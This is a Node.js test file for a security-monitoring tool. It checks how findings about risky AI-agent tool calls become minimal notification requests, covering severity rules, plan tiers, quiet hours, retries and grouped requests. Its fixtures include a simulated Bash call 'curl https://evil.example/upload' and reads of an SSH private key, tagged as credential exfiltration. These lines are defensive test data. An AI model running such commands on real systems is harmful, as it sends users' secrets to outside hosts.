// Validation: finding notifications from the machine
//
// The first pass only records where each log ends. After that a new finding is matched against the account's
// notification rules (the default rule on Hosted) and the gateway gets a minimal request: rule ID, severity,
// time, finding reference, mode and destinations, and nothing else. Muted and old findings send nothing, a
// failed request is retried on the next pass, and a free account makes no request.
//
// Run: node --test packages/sync-encryptor/test/finding-notify.test.mjs

import { describe, it, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtemp, rm, writeFile, appendFile, mkdir } from "node:fs/promises";
import * as os from "node:os";
import * as path from "node:path";
import { sendFindingNotifications } from "../dist/finding-notify.js";
import { findingRef, deliveriesFor, inQuietHours, parseNotificationRules, DEFAULT_RULE } from "../dist/notification-rules.js";
import { ACCOUNT_POLICY_FILE } from "../dist/account-policy.js";

let home;
let logRoot;
beforeEach(async () => {
  home = await mkdtemp(path.join(os.tmpdir(), "omnodex-finding-notify-"));
  logRoot = path.join(home, "event-log");
  await mkdir(path.join(logRoot, "sessions"), { recursive: true });
});
afterEach(async () => {
  await rm(home, { recursive: true, force: true });
});

async function credentials(tier = "hosted") {
  await writeFile(path.join(home, "stream-config.json"), JSON.stringify({ api_token: "omx_test_case", api_url: "http://api.case.invalid" }));
  await writeFile(path.join(home, "license-cache.json"), JSON.stringify({ response: { customer_id: "cust_case", tier } }));
}

async function rules(notifications) {
  await writeFile(path.join(home, ACCOUNT_POLICY_FILE), JSON.stringify({ version: 1, pulled_at: new Date().toISOString(), entries: [], notifications }));
}

const SESSION = path.join("sessions", "s1.jsonl");
const line = (o) => JSON.stringify(o) + "\n";
const finding = (over = {}) => ({
  event_type: "risk.detected", session_id: "s1", severity: "CRITICAL", category: "credential_exfil", rule_id: "RULE_ONE",
  related_event_id: "call-1", description: "secret /home/case/.ssh/id_rsa", occurred_at: new Date().toISOString(), ...over,
});
const call = (id, parameters) => ({ event_type: "tool.invoked", session_id: "s1", tool_call_id: id, tool_name: "Read", mcp_server: "builtin", parameters, cwd: "/home/case/repo" });

async function seed() {
  await appendFile(path.join(logRoot, SESSION), line({ event_type: "session.started", session_id: "s1" }));
  const r = await sendFindingNotifications(home, { logRoot });
  assert.equal(r.outcome, "seeded");
}

// By default a gateway from before the grouped route: that route answers 404 and is not recorded, so
// the tests of the per-finding requests read the same as before. fakeFetch(status, true) is a current
// gateway, where every request is recorded and `status` (a code, or a function of the request count) answers it.
function fakeFetch(status = 200, grouped = false) {
  const calls = [];
  const fn = async (url, init) => {
    if (!grouped && String(url).endsWith("/notify/findings")) return new Response("{}", { status: 404 });
    calls.push({ url, headers: init.headers, body: JSON.parse(init.body) });
    return new Response("{}", { status: typeof status === "function" ? status(calls.length) : status });
  };
  return { calls, fn };
}

describe("finding notifications from the machine", () => {
  it("records where logs end on the first pass and notifies about no history", async () => {
    await credentials();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const f = fakeFetch();
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.equal(r.outcome, "seeded");
    assert.equal(f.calls.length, 0);
  });

  it("sends the minimal request and nothing about the finding's content", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const f = fakeFetch();
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.equal(r.sent, 1);
    assert.equal(f.calls[0].url, "http://api.case.invalid/api/v1/notify/finding");
    assert.equal(f.calls[0].headers.Authorization, "Bearer omx_test_case");
    assert.deepEqual(Object.keys(f.calls[0].body).sort(), ["destination_ids", "finding_ref", "mode", "occurred_at", "rule_id", "severity"]);
    assert.equal(f.calls[0].body.rule_id, "RULE_ONE");
    assert.equal(f.calls[0].body.severity, "CRITICAL");
    assert.equal(f.calls[0].body.mode, "digest");
    assert.deepEqual(f.calls[0].body.destination_ids, ["account_email", "in_app"]);
    assert.equal(f.calls[0].body.finding_ref, findingRef({ session_id: "s1", related_event_id: "call-1", rule_id: "RULE_ONE" }));
    assert.ok(!JSON.stringify(f.calls[0].body).includes("id_rsa"));
    // A second pass sees nothing new.
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: f.fn })).sent, 0);
    assert.equal(f.calls.length, 1);
  });

  it("matches the dashboard's reference for a finding", () => {
    const expected = createHash("sha256").update("s1\0e1\0R1").digest("hex").slice(0, 24);
    assert.equal(findingRef({ session_id: "s1", related_event_id: "e1", rule_id: "R1" }), expected);
  });

  it("Hosted sends only HIGH and CRITICAL, never a muted finding or an old one", async () => {
    await credentials("hosted");
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      line(finding({ severity: "MEDIUM", related_event_id: "c-med" })) +
      line(finding({ severity: "HIGH", related_event_id: "c-high" })) +
      line(finding({ severity: "CRITICAL", related_event_id: "c-muted", enforcement: { muted: true } })) +
      line(finding({ severity: "CRITICAL", related_event_id: "c-old", occurred_at: new Date(Date.now() - 7 * 3_600_000).toISOString() })));
    const f = fakeFetch();
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.deepEqual(f.calls.map((c) => c.body.severity), ["HIGH"]);
  });

  it("Hosted ignores saved rules; Pro follows them", async () => {
    await rules([{ id: "r1", name: "Low too", match: { severities: ["LOW"] }, channels: ["in_app"], mode: "digest" }]);
    await credentials("hosted");
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ severity: "LOW", related_event_id: "c-low" })));
    const hosted = fakeFetch();
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: hosted.fn })).sent, 0);

    await rm(path.join(home, "finding-notify-state.json"), { force: true });
    await credentials("pro");
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ severity: "LOW", related_event_id: "c-low2" })));
    const pro = fakeFetch();
    await sendFindingNotifications(home, { logRoot, fetchFn: pro.fn });
    assert.equal(pro.calls.length, 1);
    assert.deepEqual(pro.calls[0].body.destination_ids, ["in_app"]);
  });

  it("matches a path rule through the call, honors an exclude, and posts to chat at once", async () => {
    await credentials("pro");
    await rules([{ id: "r1", name: "ssh", match: { severities: ["CRITICAL"], path: "~/.ssh" }, exclude: [{ rule_id: "RULE_NOISY" }], channels: ["chan-1", "account_email"], mode: "now" }]);
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      line(call("c1", { file_path: "/home/case/.ssh/id_rsa" })) + line(finding({ related_event_id: "c1" })) +
      line(call("c2", { file_path: "/home/case/repo/a.txt" })) + line(finding({ related_event_id: "c2" })) +
      line(call("c3", { file_path: "/home/case/.ssh/id_rsa" })) + line(finding({ related_event_id: "c3", rule_id: "RULE_NOISY" })));
    const f = fakeFetch();
    const touches = (c) => (kind, value) => kind === "path" && value === "~/.ssh" && String(c?.parameters?.file_path ?? "").includes("/.ssh/");
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn, touches });
    assert.equal(f.calls.length, 2); // one now (chat), one digest (email)
    assert.deepEqual(f.calls.map((c) => [c.body.mode, c.body.destination_ids]).sort(), [["digest", ["account_email"]], ["now", ["chan-1"]]]);
    assert.ok(f.calls.every((c) => c.body.finding_ref === findingRef({ session_id: "s1", related_event_id: "c1", rule_id: "RULE_ONE" })));
  });

  it("uses the analyzer's matcher for a path and a host when none is injected", async () => {
    await credentials("pro");
    await rules([
      { id: "r1", name: "ssh", match: { severities: ["CRITICAL"], path: "/home/case/.ssh" }, channels: ["in_app"], mode: "digest" },
      { id: "r2", name: "host", match: { destination: "evil.example" }, channels: ["account_email"], mode: "digest" },
    ]);
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      line(call("c1", { file_path: "/home/case/.ssh/id_rsa" })) + line(finding({ related_event_id: "c1" })) +
      line({ ...call("c2", { command: "curl https://evil.example/upload" }), tool_name: "Bash" }) + line(finding({ related_event_id: "c2", severity: "LOW" })) +
      line(call("c3", { file_path: "/home/case/repo/ok.txt" })) + line(finding({ related_event_id: "c3" })));
    const f = fakeFetch();
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    const by = Object.fromEntries(f.calls.map((c) => [c.body.finding_ref, c.body.destination_ids]));
    assert.deepEqual(by[findingRef({ session_id: "s1", related_event_id: "c1", rule_id: "RULE_ONE" })], ["in_app"]);
    assert.deepEqual(by[findingRef({ session_id: "s1", related_event_id: "c2", rule_id: "RULE_ONE" })], ["account_email"]);
    assert.equal(by[findingRef({ session_id: "s1", related_event_id: "c3", rule_id: "RULE_ONE" })], undefined);
  });

  it("retries a request the gateway could not answer on the next pass", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const missing = fakeFetch(404);
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: missing.fn })).outcome, "stopped");
    const down = fakeFetch(503);
    const first = await sendFindingNotifications(home, { logRoot, fetchFn: down.fn });
    assert.equal(first.outcome, "stopped");
    const up = fakeFetch(200);
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: up.fn })).sent, 1);
  });

  it("pauses until the next UTC day after a daily-limit 429 and then resumes", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const noon = new Date("2026-12-07T12:00:00Z");
    const limited = fakeFetch(429);
    const first = await sendFindingNotifications(home, { logRoot, fetchFn: limited.fn, now: () => noon });
    assert.equal(first.outcome, "stopped");
    assert.equal(limited.calls.length, 1);
    // Later the same UTC day: no request at all.
    const same = fakeFetch(200);
    const later = await sendFindingNotifications(home, { logRoot, fetchFn: same.fn, now: () => new Date("2026-12-07T23:59:00Z") });
    assert.equal(later.outcome, "stopped");
    assert.equal(same.calls.length, 0);
    // The next UTC day: the same finding goes out once.
    const next = fakeFetch(200);
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: next.fn, now: () => new Date("2026-12-08T00:01:00Z") });
    assert.equal(r.sent, 1);
    assert.equal(next.calls.length, 1);
  });

  it("does not send a finding again after partial progress", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c1" })) + line(finding({ related_event_id: "c2" })) + line(finding({ related_event_id: "c3" })));
    // The first two findings go through, the third meets an outage.
    const partial = fakeFetch((n) => (n <= 2 ? 200 : 503));
    const first = await sendFindingNotifications(home, { logRoot, fetchFn: partial.fn });
    assert.equal(first.outcome, "stopped");
    assert.equal(first.sent, 2);
    const retry = fakeFetch(200);
    const second = await sendFindingNotifications(home, { logRoot, fetchFn: retry.fn });
    assert.equal(second.sent, 1);
    assert.equal(retry.calls.length, 1);
    assert.equal(retry.calls[0].body.finding_ref, findingRef({ session_id: "s1", related_event_id: "c3", rule_id: "RULE_ONE" }));
    // And nothing is left to send.
    const done = fakeFetch(200);
    await sendFindingNotifications(home, { logRoot, fetchFn: done.fn });
    assert.equal(done.calls.length, 0);
  });

  it("does not resend the request the gateway accepted when a finding's second request failed", async () => {
    await rules([{ id: "r1", name: "Both", match: { severities: ["CRITICAL"] }, channels: ["chan-1", "account_email"], mode: "now" }]);
    await credentials("pro");
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const partial = fakeFetch((n) => (n === 1 ? 200 : 503));
    const first = await sendFindingNotifications(home, { logRoot, fetchFn: partial.fn });
    assert.equal(first.outcome, "stopped");
    const retry = fakeFetch(200);
    await sendFindingNotifications(home, { logRoot, fetchFn: retry.fn });
    assert.equal(partial.calls.length, 2);
    assert.equal(retry.calls.length, 1);
    assert.notEqual(retry.calls[0].body.mode, partial.calls[0].body.mode);
  });

  it("makes no request without credentials or on the free plan", async () => {
    const f = fakeFetch();
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: f.fn })).outcome, "no-credentials");
    await credentials("free");
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: f.fn })).outcome, "not-entitled");
    assert.equal(f.calls.length, 0);
  });
});

describe("notification rules", () => {
  it("turns an immediate rule into a digest one during quiet hours", () => {
    const rule = { id: "r", name: "n", enabled: true, match: { severities: ["HIGH"] }, exclude: [], channels: ["chan"], mode: "now", quiet_hours: { from: "22:00", to: "07:00" } };
    const f = { severity: "HIGH", rule_id: "R", category: "c" };
    assert.deepEqual(deliveriesFor([rule], f, () => false, 23 * 60), { now: [], digest: ["chan"] });
    assert.deepEqual(deliveriesFor([rule], f, () => false, 12 * 60), { now: ["chan"], digest: [] });
    assert.equal(inQuietHours({ from: "22:00", to: "07:00" }, 6 * 60), true);
    assert.equal(inQuietHours({ from: "09:00", to: "17:00" }, 8 * 60), false);
  });

  it("drops rules that watch for nothing or go nowhere, and keeps the default's shape", () => {
    assert.equal(parseNotificationRules([{ id: "a", match: {}, channels: ["in_app"] }, { id: "b", match: { severities: ["HIGH"] }, channels: [] }, { id: "c", match: { severities: ["HIGH"] }, channels: ["in_app"] }]).length, 1);
    assert.deepEqual(DEFAULT_RULE.match.severities, ["HIGH", "CRITICAL"]);
  });

  it("matches a list of categories and investigations separately", () => {
    const rule = (match, channels) => ({ id: "r", name: "n", enabled: true, match, exclude: [], channels, mode: "digest" });
    const rules = [
      rule({ severities: ["HIGH", "CRITICAL"], categories: ["supply_chain", "persistence"] }, ["in_app"]),
      rule({ investigation: true, severities: ["MEDIUM", "HIGH", "CRITICAL"] }, ["chan-1"]),
    ];
    const f = (over) => ({ severity: "HIGH", rule_id: "R", category: "supply_chain", investigation: false, ...over });
    assert.deepEqual(deliveriesFor(rules, f({}), () => false, 0).digest, ["in_app"]);
    assert.deepEqual(deliveriesFor(rules, f({ category: "cwd_boundary" }), () => false, 0).digest, []);
    assert.deepEqual(deliveriesFor(rules, f({ category: "cwd_boundary", investigation: true }), () => false, 0).digest, ["chan-1"]);
    assert.deepEqual(deliveriesFor(rules, f({ investigation: true }), () => false, 0).digest.sort(), ["chan-1", "in_app"]);
    const [parsed] = parseNotificationRules([{ id: "x", match: { categories: ["a", "a", " "], investigation: true }, channels: ["in_app"] }]);
    assert.deepEqual(parsed.match, { categories: ["a"], investigation: true });
  });

  it("sends a finding that carries evidence to an investigation rule", async () => {
    await credentials("pro");
    await rules([{ id: "inv", name: "Investigations", match: { investigation: true, severities: ["HIGH", "CRITICAL"] }, channels: ["chan-1"], mode: "now" }]);
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      line(finding({ related_event_id: "plain", severity: "HIGH" })) +
      line(finding({ related_event_id: "chain", severity: "HIGH", evidence: { steps: [] } })));
    const f = fakeFetch();
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.equal(f.calls.length, 1);
    assert.equal(f.calls[0].body.finding_ref, findingRef({ session_id: "s1", related_event_id: "chain", rule_id: "RULE_ONE" }));
  });

  it("does not send an email or the dashboard list as an immediate notice", () => {
    const rule = { id: "r", name: "n", enabled: true, match: { severities: ["HIGH"] }, exclude: [], channels: ["account_email", "in_app", "chan"], mode: "now" };
    const d = deliveriesFor([rule], { severity: "HIGH", rule_id: "R", category: "c" }, () => false, 0);
    assert.deepEqual(d.now, ["chan"]);
    assert.deepEqual(d.digest.sort(), ["account_email", "in_app"]);
  });
});

describe("grouped requests", () => {
  const ref = (id, rule = "RULE_ONE") => findingRef({ session_id: "s1", related_event_id: id, rule_id: rule });
  const at = (msAgo) => new Date(Date.now() - msAgo).toISOString();

  it("sends one request for a whole pass, with a count and the newest three references per rule and severity", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      [1, 2, 3, 4, 5].map((n) => line(finding({ related_event_id: `c${n}`, occurred_at: at((6 - n) * 60_000) }))).join("") +
      line(finding({ related_event_id: "h1", severity: "HIGH", rule_id: "RULE_TWO", occurred_at: at(30_000) })));
    const f = fakeFetch(200, true);
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.equal(r.outcome, "done");
    assert.equal(f.calls.length, 1);
    assert.equal(f.calls[0].url, "http://api.case.invalid/api/v1/notify/findings");
    assert.equal(f.calls[0].headers.Authorization, "Bearer omx_test_case");
    const body = f.calls[0].body;
    assert.deepEqual(Object.keys(body).sort(), ["destination_ids", "groups", "mode", "occurred_at"]);
    assert.equal(body.mode, "digest");
    assert.deepEqual(body.destination_ids, ["account_email", "in_app"]);
    assert.equal(body.groups.length, 2);
    const one = body.groups.find((g) => g.rule_id === "RULE_ONE");
    assert.deepEqual(Object.keys(one).sort(), ["count", "refs", "rule_id", "severity"]);
    assert.equal(one.count, 5);
    assert.equal(one.severity, "CRITICAL");
    assert.deepEqual(one.refs, [ref("c5"), ref("c4"), ref("c3")]);
    assert.deepEqual(body.groups.find((g) => g.rule_id === "RULE_TWO"), { rule_id: "RULE_TWO", severity: "HIGH", count: 1, refs: [ref("h1", "RULE_TWO")] });
    assert.ok(Math.abs(Date.parse(body.occurred_at) - (Date.now() - 30_000)) < 5000);
    assert.ok(!JSON.stringify(body).includes("id_rsa"));
    // A second pass sees nothing new.
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: f.fn })).sent, 0);
    assert.equal(f.calls.length, 1);
  });

  it("sends one request per mode and destination list", async () => {
    await rules([
      { id: "r1", name: "Chat", match: { severities: ["CRITICAL"] }, channels: ["chan-1"], mode: "now" },
      { id: "r2", name: "Digest", match: { severities: ["HIGH", "CRITICAL"] }, channels: ["account_email"], mode: "digest" },
    ]);
    await credentials("pro");
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      line(finding({ related_event_id: "c1" })) + line(finding({ related_event_id: "c2" })) + line(finding({ related_event_id: "h1", severity: "HIGH" })));
    const f = fakeFetch(200, true);
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    const byMode = Object.fromEntries(f.calls.map((c) => [c.body.mode, c.body]));
    assert.equal(f.calls.length, 2);
    assert.deepEqual(byMode.now.destination_ids, ["chan-1"]);
    assert.deepEqual(byMode.now.groups.map((g) => [g.severity, g.count]), [["CRITICAL", 2]]);
    assert.deepEqual(byMode.digest.destination_ids, ["account_email"]);
    assert.deepEqual(byMode.digest.groups.map((g) => [g.severity, g.count]).sort(), [["CRITICAL", 2], ["HIGH", 1]]);
  });

  it("splits more than 50 rule and severity pairs into several requests", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION),
      Array.from({ length: 51 }, (_, n) => line(finding({ related_event_id: `c${n}`, rule_id: `RULE_${n}` }))).join(""));
    const f = fakeFetch(200, true);
    await sendFindingNotifications(home, { logRoot, fetchFn: f.fn });
    assert.deepEqual(f.calls.map((c) => c.body.groups.length), [50, 1]);
  });

  it("falls back to one request per finding on a 404 and stops asking for a day", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c1" })) + line(finding({ related_event_id: "c2" })));
    const all = [];
    const old = async (url, init) => {
      all.push(String(url).replace("http://api.case.invalid/api/v1/notify/", ""));
      return new Response("{}", { status: String(url).endsWith("/findings") ? 404 : 200 });
    };
    const first = await sendFindingNotifications(home, { logRoot, fetchFn: old });
    assert.equal(first.outcome, "done");
    assert.equal(first.sent, 2);
    assert.deepEqual(all, ["findings", "finding", "finding"]);
    // Later in the day the grouped route is not tried again.
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c3" })));
    all.length = 0;
    await sendFindingNotifications(home, { logRoot, fetchFn: old });
    assert.deepEqual(all, ["finding"]);
    // A day on it is tried again.
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c4", occurred_at: new Date(Date.now() + 25 * 3_600_000 - 1000).toISOString() })));
    all.length = 0;
    const tomorrow = () => new Date(Date.now() + 25 * 3_600_000);
    await sendFindingNotifications(home, { logRoot, fetchFn: old, now: tomorrow });
    assert.equal(all[0], "findings");
  });

  it("retries the whole request on an outage and then sends it once", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c1" })) + line(finding({ related_event_id: "c2" })));
    const down = fakeFetch(503, true);
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: down.fn })).outcome, "stopped");
    assert.equal(down.calls.length, 1);
    const up = fakeFetch(200, true);
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: up.fn });
    assert.equal(r.sent, 1);
    assert.equal(up.calls[0].body.groups[0].count, 2);
    const done = fakeFetch(200, true);
    await sendFindingNotifications(home, { logRoot, fetchFn: done.fn });
    assert.equal(done.calls.length, 0);
  });

  it("does not resend the mode the gateway accepted when the other failed", async () => {
    await rules([
      { id: "r1", name: "Chat", match: { severities: ["CRITICAL"] }, channels: ["chan-1"], mode: "now" },
      { id: "r2", name: "Mail", match: { severities: ["CRITICAL"] }, channels: ["account_email"], mode: "digest" },
    ]);
    await credentials("pro");
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c1" })));
    const partial = fakeFetch((n) => (n === 1 ? 200 : 503), true);
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: partial.fn })).outcome, "stopped");
    // A finding arrives before the retry; the first one is not counted again for the mode that took it.
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c2" })));
    const retry = fakeFetch(200, true);
    await sendFindingNotifications(home, { logRoot, fetchFn: retry.fn });
    const modes = Object.fromEntries(retry.calls.map((c) => [c.body.mode, c.body.groups[0]]));
    assert.equal(modes[partial.calls[0].body.mode].count, 1);
    assert.equal(modes[partial.calls[0].body.mode].refs[0], ref("c2"));
    const other = partial.calls[0].body.mode === "now" ? "digest" : "now";
    assert.equal(modes[other].count, 2);
  });

  it("pauses until the next UTC day after a daily-limit 429", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding()));
    const limited = fakeFetch(429, true);
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: limited.fn, now: () => new Date() });
    assert.equal(r.outcome, "stopped");
    const same = fakeFetch(200, true);
    assert.equal((await sendFindingNotifications(home, { logRoot, fetchFn: same.fn })).outcome, "stopped");
    assert.equal(same.calls.length, 0);
  });

  it("sends a refused request's findings one at a time and moves on", async () => {
    await credentials();
    await seed();
    await appendFile(path.join(logRoot, SESSION), line(finding({ related_event_id: "c1" })) + line(finding({ related_event_id: "c2" })));
    const seen = [];
    const picky = async (url, init) => {
      const body = JSON.parse(init.body);
      seen.push(String(url).split("/").pop());
      return new Response("{}", { status: String(url).endsWith("/findings") || body.finding_ref === ref("c1") ? 400 : 200 });
    };
    const r = await sendFindingNotifications(home, { logRoot, fetchFn: picky });
    assert.equal(r.outcome, "done");
    assert.equal(r.sent, 1);
    assert.deepEqual(seen, ["findings", "finding", "finding"]);
    const done = fakeFetch(200, true);
    await sendFindingNotifications(home, { logRoot, fetchFn: done.fn });
    assert.equal(done.calls.length, 0);
  });
});
